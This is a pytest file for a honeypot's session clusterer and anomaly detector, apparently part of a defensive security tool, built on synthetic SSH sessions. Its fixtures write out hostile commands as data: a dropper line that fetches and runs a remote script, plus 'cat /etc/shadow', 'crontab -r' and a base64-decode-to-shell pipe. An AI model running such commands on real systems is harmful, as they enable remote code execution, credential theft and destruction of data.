"""The clusterer and the anomaly detector on sessions that differ in what they did."""

import json

import numpy as np
import pytest

from app.ai.anomaly_detector import AnomalyDetector, features_from_session
from app.ai.clustering import BehaviouralClusterer, default_features, extract
from app.ai.session_view import run_rules
from app.tools import eval_behaviour


def session(kind, n=0):
    base = {"protocol": "ssh", "commands": [], "transcript": [], "credentials": [], "uploads": [], "events": [],
            "duration_seconds": 2.0 + (n % 7) / 10, "failed_logins": 0, "campaign": kind}
    if kind == "guessing":
        base.update(credentials=[{"username": "root", "password": str(i), "success": False} for i in range(3)], failed_logins=3)
    elif kind == "tunnel":
        base.update(credentials=[{"username": "root", "password": "x", "success": True}], duration_seconds=40.0 + n % 9,
                    events=[{"event_type": "direct_tcpip", "dest_host": "198.51.100.9", "dest_port": 25}])
    elif kind == "dropper":
        base.update(credentials=[{"username": "root", "password": "x", "success": True}], duration_seconds=9.0 + n % 5,
                    commands=[f"cd /tmp; wget http://198.51.100.{n % 200}/a.sh; chmod 777 a.sh; ./a.sh"],
                    events=[{"event_type": "file_download", "url": f"http://198.51.100.{n % 200}/a.sh"}])
    elif kind == "looker":
        base.update(credentials=[{"username": "root", "password": "x", "success": True}], duration_seconds=11.0 + n % 5,
                    commands=["uname -a", "cat /proc/cpuinfo", "w"])
    return base


KINDS = ("guessing", "tunnel", "dropper", "looker")


def vectors(sessions):
    return np.array([extract(s, run_rules(s)) for s in sessions])


@pytest.fixture
def fitted(tmp_path):
    clusterer = BehaviouralClusterer(str(tmp_path / "clusters.pkl"))
    # One of them connected for a day: it used to stretch the axis on which
    # everything else was told apart.
    many = [session(kind, n) for n in range(60) for kind in KINDS] + [{**session("tunnel"), "duration_seconds": 86400.0}]
    clusterer.fit(vectors(many), default_features())
    return clusterer


def test_sessions_that_did_different_things_are_in_different_clusters(fitted):
    placed = {kind: {fitted.assign_session(s, run_rules(s))["cluster"] for s in (session(kind, n) for n in range(100, 130))}
              for kind in KINDS}
    assert all(len(clusters) == 1 for clusters in placed.values())
    assert len(set.union(*placed.values())) == len(KINDS)


def test_a_session_like_none_of_them_is_an_outlier_and_a_usual_one_is_not(fitted):
    strange = {**session("looker"), "commands": ["cat /etc/shadow", "crontab -r", "echo x | base64 -d | sh"] * 40,
               "uploads": [{"filename": str(i)} for i in range(30)], "failed_logins": 400}
    assert fitted.assign_session(strange, run_rules(strange))["is_outlier"]
    usual = session("dropper", 3)
    assert not fitted.assign_session(usual, run_rules(usual))["is_outlier"]


def test_a_model_fitted_on_the_first_feature_set_still_places_sessions(tmp_path):
    old = ["duration_seconds", "command_count", "unique_command_ratio", "command_rate_per_min", "tool_count",
           "intent_count", "complexity_score", "failed_logins", "upload_count", "obfuscation_depth"]
    many = [session(kind, n) for n in range(30) for kind in KINDS]
    path = str(tmp_path / "old.pkl")
    BehaviouralClusterer(path).fit(np.array([extract(s, run_rules(s), old) for s in many]), old)
    again = BehaviouralClusterer(path).assign_session(many[0], run_rules(many[0]))
    assert again["fitted"] and again["cluster"] is not None


def test_scoring_together_is_scoring_one_by_one():
    detector = AnomalyDetector("/nonexistent/model.pkl")
    rows = [features_from_session(session(kind, n)) for n in range(5) for kind in KINDS]
    assert detector.detect_batch(rows) == [detector.detect(row) for row in rows]
    assert detector.detect_batch([]) == []


# -- the measurement ----------------------------------------------------------

def test_the_report_judges_against_campaigns_the_models_never_saw(tmp_path):
    def write(name, kinds, per):
        path = tmp_path / name
        path.write_text("".join(json.dumps(session(kind, n)) + "\n" for n in range(per) for kind in kinds))
        return str(path)

    out = tmp_path / "report.json"
    fit = write("one.jsonl", KINDS[:3], 80)
    test = write("two.jsonl", KINDS, 40)
    assert eval_behaviour.main(["--fit", fit, "--test", test, "--dataset-description", "made up", "--out", str(out)]) == 0
    report = json.loads(out.read_text())
    day = report["test"]["two"]
    assert report["fit"]["campaigns"] == 3 and day["sessions"] == 160
    assert day["anomaly"]["new"]["campaigns"] == 1 and day["anomaly"]["new"]["share_of_all"] == 0.25
    assert day["clusters"]["adjusted_rand"] > 0.6
    assert "wget" not in out.read_text()


def test_a_scattered_campaign_is_seen_as_one():
    together = eval_behaviour.judge_clusters([0] * 10 + [1] * 10, ["a"] * 10 + ["b"] * 10)
    scattered = eval_behaviour.judge_clusters([0, 1] * 10, ["a"] * 10 + ["b"] * 10)
    assert together["adjusted_rand"] == 1.0 and together["campaign_kept_together"] == 1.0
    assert scattered["adjusted_rand"] < 0.1 and scattered["campaign_kept_together"] == 0.5
